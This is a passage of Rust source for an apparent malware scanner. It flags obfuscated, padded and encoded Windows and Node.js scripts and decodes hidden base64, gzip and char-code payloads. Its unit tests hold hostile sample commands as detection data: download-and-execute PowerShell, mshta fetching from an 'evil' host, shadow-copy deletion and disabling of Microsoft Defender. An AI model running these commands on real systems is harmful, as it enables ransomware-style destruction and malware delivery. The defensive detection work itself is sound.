        runs_decoded |= built >= 15 && t.contains("eval(");
        // obfuscator.io's _0x4b07 names, or String['\x66r'+'omC'+'harCode']: code a generator wrote
        generated |= t.matches("_0x").count() >= 50 || t.matches("['\\x").count() >= 10;
        // in megabytes of code without WScript, .run is an app bundle's own method (Playwright, Windhawk)
        if !downloader && (t.len() < 1 << 20 || t.contains("wscript")) && (t.contains("xmlhttp") || t.contains("winhttprequest")) && t.contains(".run(") && t.contains("powershell") {
            out.push("Suspicious script: Downloads and runs code".to_string());
        }
    }
    // Node.js droppers and npm worms: one huge line that unpacks itself with eval and new Function, and can start
    // programs. "Script:", so it also counts inside node_modules (0 of 16,152 clean small scripts match)
    if ext == ".js" && (4096..65536).contains(&data.len()) && t.matches("new function").count() >= 2
        && ["child_process", "eval(", "fromcharcode", "require("].iter().all(|k| t.contains(k))
        && t.lines().any(|l| l.len() * 10 >= t.len() * 7) {
        out.push("Script: Unpacks hidden code and can start programs (Node.js)".to_string());
    }
    if matches!(ext, ".js" | ".jse" | ".wsf" | ".hta") && filler(data) {
        out.push("Suspicious script: Real code hidden among filler".to_string());
    }
    if ext == ".vbs" && raw.len() >= 16 << 10 {
        // nearly all of it is text in quotes, glued together and run; people's own scripts are mostly code
        let quoted: usize = raw.lines().flat_map(|l| l.split('"').skip(1).step_by(2)).filter(|s| s.len() >= 40).map(str::len).sum();
        runs_decoded |= quoted * 4 >= raw.len() * 3;
    }
    if matches!(ext, ".bat" | ".cmd") && raw.len() >= 100 << 10 {
        // a program written out as text (behind "::", or as certutil reads it), more than half of the file
        let text: usize = raw.lines().map(|l| l.trim().trim_start_matches(':')).filter(|l| l.len() >= 60 && l.bytes().all(|b| b.is_ascii_alphanumeric() || b"+/=".contains(&b))).map(str::len).sum();
        runs_decoded |= text * 2 > raw.len();
    }
    generated |= ext == ".hta" && raw.lines().any(|l| l.len() > 100_000);
    if ext == ".vbs" && raw.len() < 1000 && ["wscript.shell", "powershell", "http", ".run"].iter().all(|k| t.contains(k)) {
        out.push("Suspicious script: Downloads and runs code".to_string());
    }
    if ext == ".ps1" && raw.len() >= 100 << 10 && t.contains("[byte[]]") {
        // a program written out as numbers
        let numbers = raw.bytes().filter(|b| b.is_ascii_hexdigit() || matches!(b, b',' | b' ' | b'x')).count();
        runs_decoded |= numbers * 20 >= raw.len() * 19;
    }
    if ext == ".js" && raw.len() < 2000 && raw.trim().lines().count() == 1 && ["require(", "child_process", "http", ".exe"].iter().all(|k| t.contains(k)) {
        out.push("Suspicious script: Downloads and runs a program (Node.js)".to_string());
    }
    if runs_decoded {
        out.push("Suspicious script: Runs code it decodes at run time".to_string());
    }
    if generated {
        out.push("Suspicious script: Machine-obfuscated code".to_string());
    }
    out
}

/// Windows Script Host code blown up past the size most scanners read: with comments and blanks, one line over and over,
/// or a payload in one endless line of text. Libraries that size are modules, or have no WScript; what the filler itself says doesn't count.
pub fn filler(data: &[u8]) -> bool {
    if data.len() < 256 << 10 {
        return false;
    }
    let raw: Vec<u8> = data.iter().filter(|&&b| b != 0).map(u8::to_ascii_lowercase).collect();
    let mut times: std::collections::HashMap<&[u8], usize> = Default::default();
    let lines: Vec<&[u8]> = raw.split(|&b| b == b'\n').map(<[u8]>::trim_ascii).filter(|l| !l.starts_with(b"//") && !(l.len() >= 100_000 && matches!(l[0], b'"' | b'\''))).collect();
    lines.iter().for_each(|l| *times.entry(l).or_default() += 1);
    let code = lines.into_iter().filter(|l| l.len() < 20 || times[l] < 1000).collect::<Vec<_>>().join(&b'\n');
    let has = |k: &[u8]| code.windows(k.len()).any(|w| w == k);
    code.len() * 10 < raw.len() * 4 && has(b"wscript") && [&b"activexobject"[..], b"createobject(\"", b"createobject('"].iter().any(|k| has(k))
        && !has(b"module.exports") && !has(b"require(")
}

/// Code slipped into a developer's own source file (the worms that spread through npm and stolen GitHub accounts):
/// one very long line after hundreds of spaces, so an editor shows only the harmless start of the line, or a small
/// Node.js script whose every name a generator wrote. For small files only (the samples have 9 to 38 KB): bundles of
/// 1 MB hold tables of spaces, as Prettier's Flow parser does, the one false alarm in 434,000 clean scripts.
pub fn injected(data: &[u8]) -> Vec<String> {
    let mut out = vec![];
    let blank = |b: &u8| matches!(b, b' ' | b'\t');
    let hidden = data.split(|&b| b == b'\n').filter(|l| l.len() > 2200).any(|l| {
        let mut at = l.iter().take_while(|b| blank(b)).count(); // indentation is not a hiding place
        while let Some(n) = l[at..].iter().position(blank) {
            let run = l[at + n..].iter().take_while(|b| blank(b)).count();
            // a string of spaces (padding tables in libraries) starts at its quote
            if run >= 200 && l.len() - at - n - run >= 2000 && !matches!(l[at + n - 1], b'"' | b'\'' | b'`') {
                return true;
            }
            at += n + run;
        }
        false
    });
    if hidden {
        out.push("Script: Long code pushed out of sight behind spaces".to_string());
    }
    let has = |k: &[u8]| data.windows(k.len()).any(|w| w == k);
    if data.windows(3).filter(|w| w == b"_0x").count() >= 200 && has(b"require(")
        && [&b"child_process"[..], b"process.env", b"global["].iter().any(|k| has(k)) {
        out.push("Suspicious script: Machine-obfuscated Node.js code".to_string());
    }
    out
}

const MAX_DECODED: usize = 1 << 20; // all hidden payloads of one script together

/// UTF-16LE text (PowerShell -EncodedCommand) becomes plain bytes; anything else (an embedded program) is kept.
fn narrow(b: Vec<u8>) -> Vec<u8> {
    let wide = b.len() >= 4 && b.iter().skip(1).step_by(2).take(32).all(|&x| x == 0);
    if wide { b.into_iter().step_by(2).collect() } else { b }
}

/// gzip (GzipStream) or, when the script uses DeflateStream, raw deflate inside the base64.
fn inflate(b: Vec<u8>, deflate: bool) -> Vec<u8> {
    use std::io::Read;
    let mut out = vec![];
    let ok = if b.starts_with(&[0x1f, 0x8b]) {
        flate2::read::GzDecoder::new(&b[..]).take(MAX_DECODED as u64).read_to_end(&mut out).is_ok()
    } else {
        deflate && flate2::read::DeflateDecoder::new(&b[..]).take(MAX_DECODED as u64).read_to_end(&mut out).is_ok()
    };
    if ok && !out.is_empty() { out } else { b }
}

/// Text built from character codes: `[char]73`, `[char[]](73,69)`, `String.fromCharCode(73,69)`, VBScript
/// `Chr(73)` / `ChrW(73)`. One string per kind, in file order.
fn char_codes(lower: &str) -> Vec<Vec<u8>> {
    let mut out = vec![];
    for key in ["[char]", "chr(", "chrw(", "fromcharcode(", "[char[]](", "[char[]]@("] {
        let one = key == "[char]" || key.starts_with("chr");
        let mut s = String::new();
        for (i, _) in lower.match_indices(key) {
            let rest = &lower[i + key.len()..];
            let span = if one { &rest[..rest.find(|c: char| !c.is_ascii_digit()).unwrap_or(rest.len())] } else { rest.split(['(', ')']).next().unwrap_or("") };
            s.extend(span.split(',').filter_map(|n| { let n = n.trim(); n.strip_prefix("0x").map_or(n.parse::<u32>().ok(), |h| u32::from_str_radix(h, 16).ok()) }).filter_map(char::from_u32));
        }
        if s.len() >= 4 {
            out.push(s.into_bytes());
        }
    }
    out
}

/// Payloads a script hides, two layers deep, at most MAX_DECODED bytes in all: every base64 string of 20+
/// characters (-EncodedCommand, FromBase64String, atob, certutil blobs...), gzip/deflate inside it, and
/// char-code arrays. Garbage from strings that only look like base64 is harmless: nothing matches it.
pub fn payloads(data: &[u8]) -> Vec<Vec<u8>> {
    let (mut out, mut budget) = (vec![], MAX_DECODED);
    let mut layer = vec![narrow(data.to_vec())];
    for _ in 0..2 {
        let mut next = vec![];
        for src in &layer {
            let raw = String::from_utf8_lossy(src);
            let lower = raw.to_ascii_lowercase();
            let deflate = lower.contains("deflatestream");
            let runs = raw.split(|c: char| !(c.is_ascii_alphanumeric() || "+/=".contains(c))).filter(|r| r.len() >= 20);
            let found = runs.filter_map(base64).map(|b| narrow(inflate(b, deflate))).chain(char_codes(&lower));
            for p in found {
                if p.len() >= 4 && p.len() <= budget {
                    budget -= p.len();
                    next.push(p);
                }
            }
        }
        out.extend(next.iter().cloned());
        layer = next;
    }
    out
}

/// Rule hits on one text, and on it with the cheap tricks undone; the second says whether undoing them mattered.
fn rule_hits(t: &str) -> (Vec<String>, bool) {
    let names = |t: &str| -> Vec<String> {
        let mut v: Vec<String> = RULES.iter().filter(|(_, _, n)| near(t, n))
            .map(|(name, threat, _)| if *threat { format!("Script: {name}") } else { format!("Suspicious script: {name}") }).collect();
        v.dedup(); // same-named rules sit next to each other
        v
    };
    // Chocolatey's official install line: in Node.js's own install_tools.bat and in many developers' setup scripts
    let mut own = t.to_string();
    if t.contains("chocolatey.org/install.ps1") {
        for host in ["", "community."] {
            for q in ["'", "''", "\""] {
                own = own.replace(&format!("downloadstring({q}https://{host}chocolatey.org/install.ps1{q})"), "");
            }
        }
    }
    let t = &own;
    let (plain, clear) = (names(t), names(&deobfuscate(t)));
    let hidden = plain.is_empty() && !clear.is_empty();
    let mut all = plain;
    all.extend(clear.into_iter().filter(|h| !all.contains(h)).collect::<Vec<_>>());
    (all, hidden)
}

/// All needles within 200 characters of an occurrence of the first: one command, not words scattered
/// across a big file.
fn near(t: &str, needles: &[&str]) -> bool {
    let fit = |mut i: usize| { while !t.is_char_boundary(i) { i -= 1 } i };
    t.match_indices(needles[0]).any(|(i, _)| {
        let window = &t[fit(i.saturating_sub(200))..fit((i + 200).min(t.len()))];
        needles[1..].iter().all(|n| window.contains(n))
    })
}

/// Findings for a script's content: "Script: <rule>" (threat) or "Suspicious script: <rule>", with
/// " (decoded)" when the rule only matched a hidden payload.
pub fn check(data: &[u8]) -> Vec<String> {
    check_with(data, &payloads(data))
}

/// `check` with the payloads already decoded (the engine also runs YARA on them).
pub fn check_with(data: &[u8], payloads: &[Vec<u8>]) -> Vec<String> {
    let plain = text(data);
    let (mut hits, obfuscated) = rule_hits(&plain);
    for p in payloads {
        for h in rule_hits(&text(p)).0 {
            let d = format!("{h} (decoded)");
            if !hits.contains(&h) && !hits.contains(&d) {
                hits.push(d);
            }
        }
    }
    let encoded = [" -enc ", " -e ", " -encodedcommand ", " -ec "].iter().any(|k| plain.match_indices(k).any(|(i, _)| {
        plain[i + k.len()..].chars().take_while(|c| c.is_ascii_alphanumeric() || "+/=".contains(*c)).count() >= 16
    }));
    if encoded {
        hits.push("Suspicious script: Encoded PowerShell command".into());
    }
    // a rule that only matches after undoing the tricks means someone hid it on purpose
    if obfuscated && !encoded {
        hits.push("Suspicious script: Obfuscated command".into());
    }
    hits
}

#[cfg(test)]
mod tests {
    use super::*;

    fn b64(bytes: &[u8]) -> String {
        const T: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        bytes.chunks(3).map(|c| {
            let n = (c[0] as u32) << 16 | (*c.get(1).unwrap_or(&0) as u32) << 8 | *c.get(2).unwrap_or(&0) as u32;
            (0..4).map(|i| if i <= c.len() { T[(n >> (18 - 6 * i) & 63) as usize] as char } else { '=' }).collect::<String>()
        }).collect()
    }

    #[test]
    fn plain_rules() {
        assert_eq!(check(b"vssadmin.exe Delete Shadows /All /Quiet"), ["Script: Deletes shadow copies (ransomware)"]);
        assert_eq!(check(b"IEX (New-Object Net.WebClient).DownloadString('http://x/a')"), ["Script: Downloads and runs code"]);
        let choco = "iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))";
        assert!(check(choco.as_bytes()).is_empty() && check(choco.replace('\'', "''").as_bytes()).is_empty());
        for other in [choco.replace("community.", "evil-"), choco.replace("install.ps1", "install.ps1.evil.io/a"), format!("{choco}\niex $w.DownloadString('http://x/a')")] {
            assert_eq!(check(other.as_bytes()), ["Script: Downloads and runs code"], "{other}");
        }
        assert_eq!(check(b"$c = Invoke-RestMethod -Uri $u\niex $c"), ["Suspicious script: Downloads and runs code"]);
        assert_eq!(check(b"[ScriptBlock]::Create((New-Object Net.WebClient).DownloadString('http://x')).Invoke()"), ["Script: Downloads and runs code"]);
        assert_eq!(check(b"$w = iwr 'http://x'; & ([scriptblock]::Create($w.Content))"), ["Suspicious script: Downloads and runs code"]);
        assert_eq!(check(b"$x = (Resolve-DnsName -Type TXT a.example).Strings; iex $x"), ["Suspicious script: Runs a command fetched from DNS"]);
        assert!(check(b"Write-Host 'hello'; Get-ChildItem").is_empty());
        assert!(check(b"@echo off\r\ncopy a b\r\n").is_empty());
    }

    #[test]
    fn obfuscation_undone() {
        assert_eq!(check(b"IEX (New-Object Net.WebClient).('Down'+'loadString')('http://x')"),
                   ["Script: Downloads and runs code", "Suspicious script: Obfuscated command"]);
        assert_eq!(check(b"v^s^s^a^d^m^i^n delete shadows /all"),
                   ["Script: Deletes shadow copies (ransomware)", "Suspicious script: Obfuscated command"]);
        assert_eq!(check(b"Set-MpPref`erence -Disable`RealtimeMonitoring 1"),
                   ["Script: Turns off Microsoft Defender", "Suspicious script: Obfuscated command"]);
        assert!(check(b"$a = 'x' + 'y'; Write-Host $a").is_empty());
    }

    #[test]
    fn utf16_shortcut_text() {
        let lnk: Vec<u8> = "mshta http://evil/x.hta".encode_utf16().flat_map(|c| c.to_le_bytes()).collect();
        assert_eq!(check(&lnk), ["Script: Runs a remote script with mshta"]);
    }

    #[test]
    fn encoded_powershell_is_decoded() {
        let payload: Vec<u8> = "Set-MpPreference -DisableRealtimeMonitoring $true".encode_utf16().flat_map(|c| c.to_le_bytes()).collect();
        let cmd = format!("powershell.exe -NoP -enc {}", b64(&payload));
        assert_eq!(check(cmd.as_bytes()), ["Script: Turns off Microsoft Defender (decoded)", "Suspicious script: Encoded PowerShell command"]);
        assert_eq!(base64("aGVsbG8=").unwrap(), b"hello");
    }

    const SHADOWS: &str = "Script: Deletes shadow copies (ransomware) (decoded)";

    #[test]
    fn from_base64_string_blob() {
        let s = format!("$c = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{}')); iex $c", b64(b"vssadmin delete shadows /all /quiet"));
        assert_eq!(check(s.as_bytes()), [SHADOWS]);
    }

    #[test]
    fn long_base64_string_in_js() {
        let s = format!("var p = \"{}\";\nnew ActiveXObject('WScript.Shell').Run(atob(p));", b64(b"cmd /c vssadmin delete shadows /all"));
        assert_eq!(check(s.as_bytes()), [SHADOWS]);
    }

    #[test]
    fn gzip_and_deflate_inside_base64() {
        use std::io::Write;
        let mut gz = flate2::write::GzEncoder::new(vec![], flate2::Compression::default());
        gz.write_all(b"vssadmin delete shadows /all /quiet").unwrap();
        let s = format!("$d = New-Object IO.Compression.GzipStream([IO.MemoryStream][Convert]::FromBase64String('{}'), 0)", b64(&gz.finish().unwrap()));
        assert_eq!(check(s.as_bytes()), [SHADOWS]);
        let mut df = flate2::write::DeflateEncoder::new(vec![], flate2::Compression::default());
        df.write_all(b"vssadmin delete shadows /all /quiet").unwrap();
        let s = format!("$d = New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String('{}'), 0)", b64(&df.finish().unwrap()));
        assert_eq!(check(s.as_bytes()), [SHADOWS]);
    }

    #[test]
    fn char_code_arrays() {
        let codes = |s: &str, sep: &str, wrap: fn(u32) -> String| s.chars().map(|c| wrap(c as u32)).collect::<Vec<_>>().join(sep);
        let cmd = "vssadmin delete shadows /all";
        let ps = codes(cmd, "+", |n| format!("[char]{n}"));
        assert_eq!(check(format!("iex ({ps})").as_bytes()), [SHADOWS]);
        let js = format!("eval(String.fromCharCode({}))", codes(cmd, ",", |n| n.to_string()));
        assert_eq!(check(js.as_bytes()), [SHADOWS]);
        let vbs = format!("CreateObject(\"WScript.Shell\").Run {}", codes(cmd, " & ", |n| format!("Chr({n})")));
        assert_eq!(check(vbs.as_bytes()), [SHADOWS]);
        assert_eq!(check(format!("iex -join [char[]]({})", codes(cmd, ",", |n| n.to_string())).as_bytes()), [SHADOWS]);
    }

    #[test]
    fn concatenation_inside_a_payload() {
        let s = format!("powershell -c \"$x = [Convert]::FromBase64String('{}')\"", b64(b"'Set-MpPref'+'erence' -DisableRealtimeMonitoring 1"));
        assert_eq!(check(s.as_bytes()), ["Script: Turns off Microsoft Defender (decoded)"]);
    }

    #[test]
    fn two_layers_deep_no_more() {
        let inner: Vec<u8> = "vssadmin delete shadows /all".encode_utf16().flat_map(|c| c.to_le_bytes()).collect();
        let layer1 = format!("powershell -enc {}", b64(&inner));
        let s = format!("var a = '{}';", b64(layer1.as_bytes()));
        assert_eq!(check(s.as_bytes()), [SHADOWS]);
        let three = format!("var a = '{}';", b64(format!("x = '{}'", b64(layer1.as_bytes())).as_bytes()));
        assert!(check(three.as_bytes()).is_empty()); // a third layer is not unpacked
    }

    #[test]
    fn clean_script_with_base64_stays_clean() {
        let png = b64(&(0..600u32).map(|i| (i * 7 % 251) as u8).collect::<Vec<_>>());
        let s = format!("$logo = '{png}'\nWrite-Host ('Hello ' + $env:USERNAME)\n$h = [char]72\nGet-ChildItem C:\\Temp | Remove-Item -WhatIf");
        assert!(check(s.as_bytes()).is_empty());
        assert!(payloads(s.as_bytes()).iter().map(Vec::len).sum::<usize>() <= MAX_DECODED);
    }
}
